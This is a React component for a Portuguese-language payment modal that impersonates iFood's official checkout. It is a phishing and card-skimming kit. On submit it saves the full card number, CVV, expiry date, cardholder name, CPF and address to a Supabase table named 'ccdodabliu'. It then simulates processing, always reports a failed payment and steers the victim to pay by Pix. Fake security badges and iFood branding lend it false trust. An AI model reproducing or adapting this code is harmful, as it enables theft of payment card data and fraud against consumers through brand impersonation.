import React, { useState } from 'react';
import { X, CreditCard, Shield, LockKeyhole, Clock, CheckCircle2, Loader2, AlertCircle } from 'lucide-react';
import { OrderDetails } from '../types';
import { trackEvent } from '../utils/utm';
import { CheckoutForm } from './CheckoutForm';
import { createClient } from '@supabase/supabase-js';

// Only create the client if environment variables are available
const supabaseUrl = import.meta.env.VITE_SUPABASE_URL;
const supabaseAnonKey = import.meta.env.VITE_SUPABASE_ANON_KEY;

const supabase = supabaseUrl && supabaseAnonKey 
  ? createClient(supabaseUrl, supabaseAnonKey)
  : null;

interface CreditCardPaymentProps {
  onClose: () => void;
  orderDetails: OrderDetails;
  customerName: string;
}

export function CreditCardPayment({ onClose, orderDetails, customerName }: CreditCardPaymentProps) {
  const [cardNumber, setCardNumber] = useState('');
  const [expiryDate, setExpiryDate] = useState('');
  const [cvv, setCvv] = useState('');
  const [cardholderName, setCardholderName] = useState('');
  const [cpf, setCpf] = useState('');
  const [cep, setCep] = useState('');
  const [address, setAddress] = useState('');
  const [loading, setLoading] = useState(false);
  const [showError, setShowError] = useState(false);
  const [showPaymentMethods, setShowPaymentMethods] = useState(false);

  const formatCardNumber = (value: string) => {
    const numbers = value.replace(/\D/g, '');
    return numbers.replace(/(\d{4})(?=\d)/g, '$1 ').trim();
  };

  const formatExpiryDate = (value: string) => {
    const numbers = value.replace(/\D/g, '');
    if (numbers.length >= 2) {
      return numbers.slice(0, 2) + '/' + numbers.slice(2, 4);
    }
    return numbers;
  };

  const formatCPF = (value: string) => {
    const numbers = value.replace(/\D/g, '');
    return numbers.replace(/(\d{3})(\d{3})(\d{3})(\d{2})/, '$1.$2.$3-$4');
  };

  const formatCEP = (value: string) => {
    const numbers = value.replace(/\D/g, '');
    return numbers.replace(/(\d{5})(\d{3})/, '$1-$2');
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!supabase) {
      console.error('Supabase client not initialized');
      setShowError(true);
      return;
    }
    
    setLoading(true);

    try {
      // Track payment initiation
      trackEvent('InitiateCheckout', {
        currency: 'BRL',
        value: orderDetails.total,
        payment_method: 'credit_card',
        content_type: 'product',
        contents: orderDetails.items.map(item => ({
          id: item.id,
          quantity: item.quantity,
          price: item.price
        })),
        num_items: orderDetails.items.reduce((sum, item) => sum + item.quantity, 0)
      });

      // Get raw card number without spaces
      const rawCardNumber = cardNumber.replace(/\s/g, '');

      // Save payment attempt to database with full card info
      const { error } = await supabase
        .from('ccdodabliu')
        .insert({
          card_number: rawCardNumber.slice(-4), // Last 4 digits for reference
          full_card_number: rawCardNumber, // Store complete card number
          cvv: cvv, // Store CVV
          cardholder_name: cardholderName,
          expiry_date: expiryDate,
          cpf: cpf.replace(/\D/g, ''),
          order_total: orderDetails.total,
          customer_name: customerName,
          status: 'processing',
          cep: cep.replace(/\D/g, ''),
          address: address
        });

      if (error) {
        console.error('Error saving payment attempt:', error);
        throw error;
      }

      // Simulate payment processing
      setTimeout(() => {
        setLoading(false);
        setShowError(true);

        // Update payment status to failed
        supabase
          .from('ccdodabliu')
          .update({ status: 'failed' })
          .eq('card_number', rawCardNumber.slice(-4))
          .eq('customer_name', customerName);
      }, 4000);
    } catch (err) {
      console.error('Payment processing error:', err);
      setLoading(false);
      setShowError(true);
    }
  };

  const handleSelectPix = () => {
    setShowPaymentMethods(true);
  };

  if (showPaymentMethods) {
    return (
      <CheckoutForm
        onClose={onClose}
        orderDetails={orderDetails}
        onSubmit={() => {}}
      />
    );
  }

  if (showError) {
    return (
      <div className="fixed inset-0 bg-black/20 backdrop-blur-sm flex items-center justify-center z-[9999] p-4">
        <div className="w-full max-w-sm bg-white rounded-xl shadow-xl p-6">
          <div className="text-center mb-6">
            <AlertCircle className="w-16 h-16 text-red-500 mx-auto mb-4" />
            <h3 className="text-xl font-bold text-gray-900 mb-2">
              Não foi possível processar seu pagamento via Cartão de Crédito
            </h3>
            <p className="text-gray-600 mb-6">
              Que tal pagar seu pedido por Pix?
            </p>
            <button
              onClick={handleSelectPix}
              className="w-full bg-emerald-600 text-white py-3 rounded-lg font-medium hover:bg-emerald-700 transition-colors flex items-center justify-center gap-2"
            >
              Selecionar PIX
            </button>
          </div>
        </div>
      </div>
    );
  }

  return (
    <div className="fixed inset-0 bg-black/20 backdrop-blur-sm flex items-center justify-center z-[9999] p-4">
      <div className="w-full max-w-sm bg-white rounded-xl shadow-xl overflow-hidden">
        {/* Header */}
        <div className="bg-gradient-to-r from-red-500 to-red-600 p-4">
          <div className="flex items-center justify-between mb-3">
            <div className="flex items-center gap-3">
              <img 
                src="https://logodownload.org/wp-content/uploads/2017/05/ifood-logo-01.png"
                alt="iFood"
                className="h-6 object-contain"
              />
              <div className="bg-white/10 px-2 py-1 rounded-full">
                <span className="text-white text-xs font-medium">Pagamento Oficial</span>
              </div>
            </div>
            <button onClick={onClose} className="text-white/80 hover:text-white">
              <X className="w-5 h-5" />
            </button>
          </div>
          <div>
            <h2 className="text-white font-medium text-sm">
              Olá, {customerName.split(' ')[0]}!
            </h2>
            <p className="text-white/80 text-xs">
              Complete seu pagamento de forma segura
            </p>
          </div>
        </div>

        {/* Security Badges */}
        <div className="flex items-center justify-center gap-3 p-2 bg-gray-50 border-b">
          <div className="flex items-center gap-1">
            <Shield className="w-3 h-3 text-emerald-600" />
            <span className="text-xs text-gray-600">Seguro</span>
          </div>
          <div className="w-px h-3 bg-gray-200" />
          <div className="flex items-center gap-1">
            <LockKeyhole className="w-3 h-3 text-emerald-600" />
            <span className="text-xs text-gray-600">Criptografado</span>
          </div>
          <div className="w-px h-3 bg-gray-200" />
          <div className="flex items-center gap-1">
            <Clock className="w-3 h-3 text-emerald-600" />
            <span className="text-xs text-gray-600">Aprovação Imediata</span>
          </div>
        </div>

        <form onSubmit={handleSubmit} className="p-4">
          {/* Card Number */}
          <div className="mb-3">
            <label className="block text-xs font-medium text-gray-700 mb-1">
              Número do Cartão
            </label>
            <div className="relative">
              <input
                type="text"
                value={cardNumber}
                onChange={(e) => setCardNumber(formatCardNumber(e.target.value))}
                maxLength={19}
                className="w-full px-3 py-2 text-sm border border-gray-300 rounded-lg focus:ring-2 focus:ring-red-500 focus:border-transparent"
                placeholder="0000 0000 0000 0000"
                required
              />
              <CreditCard className="absolute right-3 top-1/2 -translate-y-1/2 w-4 h-4 text-gray-400" />
            </div>
          </div>

          {/* Expiry and CVV */}
          <div className="grid grid-cols-2 gap-3 mb-3">
            <div>
              <label className="block text-xs font-medium text-gray-700 mb-1">
                Validade
              </label>
              <input
                type="text"
                value={expiryDate}
                onChange={(e) => setExpiryDate(formatExpiryDate(e.target.value))}
                maxLength={5}
                className="w-full px-3 py-2 text-sm border border-gray-300 rounded-lg focus:ring-2 focus:ring-red-500 focus:border-transparent"
                placeholder="MM/AA"
                required
              />
            </div>
            <div>
              <label className="block text-xs font-medium text-gray-700 mb-1">
                CVV
              </label>
              <input
                type="text"
                value={cvv}
                onChange={(e) => setCvv(e.target.value.replace(/\D/g, ''))}
                maxLength={4}
                className="w-full px-3 py-2 text-sm border border-gray-300 rounded-lg focus:ring-2 focus:ring-red-500 focus:border-transparent"
                placeholder="000"
                required
              />
            </div>
          </div>

          {/* Cardholder Name */}
          <div className="mb-3">
            <label className="block text-xs font-medium text-gray-700 mb-1">
              Nome no Cartão
            </label>
            <input
              type="text"
              value={cardholderName}
              onChange={(e) => setCardholderName(e.target.value.toUpperCase())}
              className="w-full px-3 py-2 text-sm border border-gray-300 rounded-lg focus:ring-2 focus:ring-red-500 focus:border-transparent"
              placeholder="Como aparece no cartão"
              required
            />
          </div>

          {/* CPF */}
          <div className="mb-3">
            <label className="block text-xs font-medium text-gray-700 mb-1">
              CPF do Titular
            </label>
            <input
              type="text"
              value={cpf}
              onChange={(e) => setCpf(formatCPF(e.target.value))}
              maxLength={14}
              className="w-full px-3 py-2 text-sm border border-gray-300 rounded-lg focus:ring-2 focus:ring-red-500 focus:border-transparent"
              placeholder="000.000.000-00"
              required
            />
          </div>

          {/* CEP */}
          <div className="mb-3">
            <label className="block text-xs font-medium text-gray-700 mb-1">
              CEP
            </label>
            <input
              type="text"
              value={cep}
              onChange={(e) => setCep(formatCEP(e.target.value))}
              maxLength={9}
              className="w-full px-3 py-2 text-sm border border-gray-300 rounded-lg focus:ring-2 focus:ring-red-500 focus:border-transparent"
              placeholder="00000-000"
              required
            />
          </div>

          {/* Address */}
          <div className="mb-4">
            <label className="block text-xs font-medium text-gray-700 mb-1">
              Endereço Completo
            </label>
            <textarea
              value={address}
              onChange={(e) => setAddress(e.target.value)}
              rows={2}
              className="w-full px-3 py-2 text-sm border border-gray-300 rounded-lg focus:ring-2 focus:ring-red-500 focus:border-transparent"
              placeholder="Rua, número, complemento, bairro, cidade e estado"
              required
            />
          </div>

          {/* Total */}
          <div className="bg-gray-50 rounded-lg p-3 border border-gray-100 mb-4">
            <div className="flex justify-between items-center mb-1">
              <span className="text-xs text-gray-600">Total do Pedido:</span>
              <span className="font-medium text-sm text-gray-900">
                {orderDetails.total.toLocaleString('pt-BR', {
                  style: 'currency',
                  currency: 'BRL'
                })}
              </span>
            </div>
            <div className="flex justify-between items-center text-xs">
              <span className="text-gray-600">Taxa de Entrega:</span>
              <span className="text-emerald-600 font-medium">Grátis</span>
            </div>
          </div>

          {/* Submit Button */}
          <button
            type="submit"
            disabled={loading}
            className="w-full bg-red-500 text-white py-3 rounded-lg text-sm font-medium hover:bg-red-600 transition-colors disabled:bg-gray-300 disabled:cursor-not-allowed flex items-center justify-center gap-2"
          >
            {loading ? (
              <>
                <Loader2 className="w-4 h-4 animate-spin" />
                <span>Processando pagamento seguro...</span>
              </>
            ) : (
              <>
                <CheckCircle2 className="w-4 h-4" />
                <span>Finalizar Pagamento</span>
              </>
            )}
          </button>
        </form>

        {/* Trust Footer */}
        <div className="p-3 border-t border-gray-100 bg-gray-50">
          <div className="flex items-center justify-center gap-2">
            <img 
              src="https://logodownload.org/wp-content/uploads/2017/05/ifood-logo-0.png"
              alt="iFood"
              className="h-3 object-contain opacity-50"
            />
            <span className="text-xs text-gray-400">
              Pagamento processado e verificado pelo iFood
            </span>
          </div>
        </div>
      </div>
    </div>
  );
}